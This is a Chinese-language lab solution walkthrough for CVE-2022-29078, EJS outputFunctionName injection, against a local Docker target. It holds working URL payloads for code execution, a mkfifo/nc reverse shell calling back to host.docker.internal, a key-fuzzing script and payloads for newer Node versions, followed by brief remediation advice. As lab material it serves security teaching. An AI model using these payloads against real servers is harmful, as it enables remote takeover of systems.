《CVE-2022-29078 解答文件》

---

# 🔥 CVE-2022-29078 EJS Options Injection
# **漏洞說明 + 手動利用步驟 + Reverse Shell 實戰解答**

---

# 📌 **1. 漏洞背景：什麼是 EJS Options Injection？**

EJS（Embedded JavaScript Templates）是一個 Node.js 的模板引擎。

當開發者使用：

```
ejs.renderFile(path, data, options)
```

其中 **`options`** 會被傳進 EJS 的輸出函式生成邏輯。

EJS 中有一個危險參數叫：

***outputFunctionName***

它會影響 EJS 用於輸出 HTML 的「函式名稱」。

**如果攻擊者能控制 outputFunctionName，
EJS 會把該值「原封不動嵌入 JavaScript」，形成 RCE（遠端程式碼執行）。**

---

# 📌 **2. 本靶機的漏洞點在哪？**

`/user` 這個 endpoint：

```js
app.get('/user', (req, res) => {
  const id = req.query.id || '1';
  const user = users[id] || users[1];

  // 💣 不安全：直接把 query.settings 丟到 EJS options
  const options = req.query.settings || {};

  ejs.renderFile('views/user.ejs', { user }, options, (err, html) => {
    res.send(html);
  });
});
```

重點：

###  使用者可控 → `settings[...]`
###  `options` 成功被傳入 EJS
###  EJS 版本含有 outputFunctionName Injection 的 CVE
###  模板中有 `<%= user.name %>` → 會觸發 outputFunctionName

因此：

**任何人都能從 URL 直接注入 JavaScript → 執行 OS 命令 → 拿到反彈 shell**

---

# ⭐ 為什麼 `<%= user.name %>` 會「觸發」 outputFunctionName？

# 🔥 1. EJS 模板會被編譯成 JavaScript function

程式碼：

ejs
```
<p>Hi, <%= user.name %></p>
```

EJS 不會直接一行一行 render，它會做：

1. **先把整份 EJS 轉成 JavaScript function**
2. **再執行這個 function**

例如，它會把模板編譯成類似：

```js
function anonymous(data) {
  var __output = "";
  __append("<p>Hi, ");
  __append(user.name);
  __append("</p>");
  return __output;
}
```

也就是：

* `<%= ... %>` 的內容會被放進 `__append()`
* 這個 `__append()` 就是 EJS 用來「輸出字串」的 function

---

# 🔥 2. outputFunctionName 就是 EJS 决定「append function 名稱」的地方

預設 append function 名字是：

* `__append`
* `_append`

但如果攻擊者傳入：

```
settings[outputFunctionName]=x;console.log(123);s
```

那 EJS 在編譯模板時會變成：

```js
function anonymous(data) {
  var x;console.log(123);s = "";
  x;console.log(123);s("<p>Hi, ");
  x;console.log(123);s(user.name);
  x;console.log(123);s("</p>");
}
```

注意這句：

```js
var x;console.log(123);s = "";
```

這代表：

### ✔ JavaScript 在「模板編譯階段」就直接執行了：

```
console.log(123)
```

---

### 只要模板裡存在至少一個 `<%=`，攻擊者就能利用 outputFunctionName 注入

源碼中有這段：

```ejs
<h2>會員資料</h2>
<p><strong>姓名：</strong><%= user.name %></p>
```

攻擊者傳：

```
settings[outputFunctionName]=x;child_process.exec("id");s
```

模板編譯後：

```js
x;global.process.mainModule
   .require("child_process")
   .exec("id");s(user.name)
```

→ 於是它就直接執行 OS command。

---


# 📌 **3. 驗證漏洞**

1. 進入漏洞頁面：

```
http://localhost:3000/user?id=1
```

2. 在 URL 加上：

```
&settings[outputFunctionName]=x;console.log("HACKED");s
```

完整 URL：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x;console.log("HACKED");s
```

3. 查看啟動 docker 的 terminal
   你會看到：

```
HACKED
```

恭喜，EJS outputFunctionName 已被成功覆蓋 → 能執行任意 JS。

---

# 📌 **4. OS Command Execution（OS RCE）**

因為 Node.js 裡你可以 require built-in module：

```
process.mainModule.require("child_process")
```

所以加入：

```
child_process.exec("id")
```

例如：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x;global.process.mainModule.require("child_process").exec("id");s
```

檢查 Docker console，可以看到：

```
uid=0(root) gid=0(root)
```

---

# 📌 **5. 反彈 Shell（完整方法）**

### 在 Host 開 listener

```bash
nc -l 1337
```

### 如果 Docker VM 跟 ATTACKER IP 都在本機，容器要打回 Host 需用：

```
host.docker.internal
```

---

## 🚀 Payload（可直接用）

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3Bglobal.process.mainModule.require%28%22child_process%22%29.exec%28%22mkfifo%20/tmp/f%3B%20/bin/sh%20-i%20%3C%20/tmp/f%202%3E%261%20%7C%20nc%20host.docker.internal%201337%20%3E%20/tmp/f%22%29%3Bs
```

明碼 Payload 是：

```
mkfifo /tmp/f
/bin/sh -i < /tmp/f 2>&1 | nc host.docker.internal 1337 > /tmp/f
```

---

所以整個漏洞鏈為：

```
URL → EJS options injection → outputFunctionName 注入 → JS eval → child_process.exec → OS Command → Reverse shell
```

這是一個完整的 RCE。

---

# 📌 **8. 如何修補？**

1. **永遠不要把使用者輸入直接放進 EJS options**
2. 使用白名單方式：

```js
ejs.renderFile('view.ejs', data, {
  strict: true,
});
```

3. 更新 EJS 版本到至少 3.1.9 修補 CVE-2022-29078
4. 不要在模板語法中使用 `outputFunctionName`
5. 不要信任 query string

---
# Appendix 

`query.settings` 其實就是 **Express 幫你把 URL Query String 解析成物件後的結果**。

你只要理解：

# `req.query` = 把 URL 裡的 `?後面參數` 變成一個 JavaScript 物件

舉例：

```
/user?id=1&role=admin
```

在 Express 裡會變成：

```js
req.query = {
  id: "1",
  role: "admin"
}
```

---

# `query.settings`？

當 URL 長這樣：

```
/user?id=1&settings[color]=red&settings[size]=L
```

Express 會自動解析：

```js
req.query = {
  id: "1",
  settings: {
    color: "red",
    size: "L"
  }
}
```

因此：

* `settings` 不是什麼特別保留字
* 就只是 query string 裡用中括號的方式產生出的一個巢狀物件

---


如果你打：

```
/user?id=1&settings[debug]=true
```

Express 會看到中括號 → 變成：

```js
req.query.settings = {
  debug: "true"
}
```

如果你打：

```
/user?id=1&settings[outputFunctionName]=evilJS
```

Express 會變成：

```js
req.query.settings = {
  outputFunctionName: "evilJS"
}
```

而 EJS 會在 render 時直接使用：

```
ejs.renderFile(template, data, options)
```

其中：

```
options.outputFunctionName = "evilJS"
```

→ EJS 會套用你的 function 名字
→ 在產生模板 function 時直接把內容 eval
→ RCE 成立。

---


# Advance
**在黑箱測試（Black-box）時，你完全看不到程式碼，那要怎麼知道後端的「巢狀結構」？**

常見結構：
```
settings[outputFunctionName]
settings[view options][outputFunctionName]
options[render][outputFunctionName]
foo[bar][baz][outputFunctionName]
```

---

# 🎯 **黑箱測試時，如何發現 EJS Options Injection 的巢狀結構？**

---

# 🧪 **Step 1：測試是否能控制 EJS Options 類型的參數**

先用最常見的：

```
?settings[outputFunctionName]=x;console.log('TEST');s
```

如果伺服器端 console 有動靜 → 中了

---

# 🧪 **Step 2：多層巢狀 brute-forcing**

測：
```
?settings[view options][outputFunctionName]=x;console.log('TEST');s
```

```
?options[outputFunctionName]=x;console.log('TEST');s
```

```
?config[options][outputFunctionName]=x;console.log('TEST');s
```

```
?ejs[outputFunctionName]=x;console.log('TEST');s
```

```
?foo[bar][outputFunctionName]=x;console.log('TEST');s
```

---

# 🧪 **Step 3：利用錯誤訊息反推出巢狀結構**

EJS 特性是：

* 如果 options 是不合法的 → 會拋出模板編譯錯誤
* 錯誤訊息通常會包含「你控制的 key」
* 透過錯誤訊息你能知道它實際被放在哪裡

例如伺服器拋出：

```
TypeError: x;console.log('TEST');s is not a function
```

這表示：

```
outputFunctionName = "x;console.log('TEST');s"
```

已經成功被 EJS 使用

---

# 🔥 **Step 4：自動化巢狀結構枚舉（Pro Red Team 版本）**

用 Python 自動 fuzz：

```python
keys = ["settings", "options", "view options", "render", "config", "ejs", "foo", "bar"]

for a in keys:
    for b in keys:
        url = f"/user?{a}[{b}][outputFunctionName]=x;console.log('TEST');s"
        # 自動發送 request
```

---


---

# 🧩 Node 版本相容性：RCE Payload（新舊版都保留）

> `process.mainModule` 自 Node 14 起被標記 deprecated，**Node 20+ 預設為 `undefined`**。
> 本靶機 `Dockerfile` 鎖 `node:18-alpine`，所以原始 payload 可直接用；但若有人改用新版 Node
> 測試，`mainModule` 會失效。以下同時保留兩版，並提供自動 fallback 的通用版。

## ① 舊版 Node（≤ 18，本靶機預設環境）

```
?id=1&settings[outputFunctionName]=x;global.process.mainModule.require('child_process').execSync('id');s
```

## ② 新版 Node（≥ 20 / 22）

Node 22.3+ 提供 `process.getBuiltinModule()`：

```
?id=1&settings[outputFunctionName]=x;global.process.getBuiltinModule('child_process').execSync('id');s
```

## ③ 通用版（新舊自動 fallback，建議收錄）

明碼：

```
x;(global.process.mainModule?global.process.mainModule.require('child_process'):global.process.getBuiltinModule('child_process')).execSync('id > /tmp/pwned 2>&1');s
```

URL-encoded（可直接貼網址列，寫檔到 `/tmp/pwned` 驗證）：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3B%28global.process.mainModule%3Fglobal.process.mainModule.require%28%27child_process%27%29%3Aglobal.process.getBuiltinModule%28%27child_process%27%29%29.execSync%28%27id%20%3E%20/tmp/pwned%202%3E%261%27%29%3Bs
```

驗證：容器內 `cat /tmp/pwned` 會看到 `uid=...` → RCE 成立。

## ④ 通用版 Reverse Shell

先在 host 開 listener：`nc -l 1337`（容器打回 host 用 `host.docker.internal`）。

明碼：

```
x;(global.process.mainModule?global.process.mainModule.require('child_process'):global.process.getBuiltinModule('child_process')).exec("mkfifo /tmp/f; /bin/sh -i < /tmp/f 2>&1 | nc host.docker.internal 1337 > /tmp/f");s
```

URL-encoded：

```
http://localhost:3000/user?id=1&settings[outputFunctionName]=x%3B%28global.process.mainModule%3Fglobal.process.mainModule.require%28%27child_process%27%29%3Aglobal.process.getBuiltinModule%28%27child_process%27%29%29.exec%28%22mkfifo%20/tmp/f%3B%20/bin/sh%20-i%20%3C%20/tmp/f%202%3E%261%20%7C%20nc%20host.docker.internal%201337%20%3E%20/tmp/f%22%29%3Bs
```

> 註：注入的程式碼在 **EJS 模板「編譯階段」** 執行，輸出會進到 **server/容器的 stdout**，
> HTTP 回應本身通常是 500 或壞掉的頁面——這是正常現象，RCE 已經發生。
